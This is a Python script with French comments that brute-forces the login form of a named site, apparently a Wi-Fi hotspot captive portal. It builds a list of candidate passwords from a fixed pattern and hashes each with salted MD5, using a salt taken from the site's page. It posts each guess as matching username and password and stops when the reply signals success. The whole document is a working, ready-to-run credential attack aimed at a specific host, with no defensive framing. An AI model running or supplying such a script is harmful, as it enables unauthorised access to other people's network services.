import requests
import hashlib
import itertools
import string

# URL du formulaire de login
url = "http://boncoin.tg/login"   # ⚠️ fonctionne seulement si le site est accessible sur ton réseau

# Sel utilisé par le site (vu dans le code HTML)
salt = "\076\217\322\144\033\175\355\176\266\075\315\163\335\340\312\264\312"

letters = string.ascii_lowercase
digits = "123456789"

def no_consecutive_letters(seq):
    return all(abs(ord(seq[i+1]) - ord(seq[i])) != 1 for i in range(len(seq)-1))

def not_consecutive_digits(d1, d2):
    return abs(int(d1) - int(d2)) != 1

# Génération des combinaisons valides
passwords = []
for last_digit in digits:
    if last_digit != "4" and not_consecutive_digits("4", last_digit):
        for middle_letters in itertools.permutations([c for c in letters if c != "w"], 2):
            if no_consecutive_letters(middle_letters):
                passwords.append("4w" + "".join(middle_letters) + last_digit)

print("Nombre total de combinaisons :", len(passwords))

# Boucle brute force avec requests
for idx, pwd in enumerate(passwords, start=1):
    # Calcul du hash MD5 avec le sel
    md5_input = salt + pwd
    hashed_pwd = hashlib.md5(md5_input.encode("utf-8")).hexdigest()

    # Préparer les données POST
    data = {
        "username": pwd,
        "password": hashed_pwd,
        "dst": "http://www.msftconnecttest.com/redirect",
        "popup": "true"
    }

    try:
        r = requests.post(url, data=data, timeout=5)
        print(f"[{idx}/{len(passwords)}] → Test: {pwd}/{pwd} | Status: {r.status_code}")

        # Vérifier si la réponse contient un indice de succès
        if "réussie" in r.text.lower() or "success" in r.text.lower():
            print("✅ Identifiants trouvés :", pwd, pwd)
            break
    except Exception as e:
        print(f"[{idx}/{len(passwords)}] → Erreur réseau: {e}")
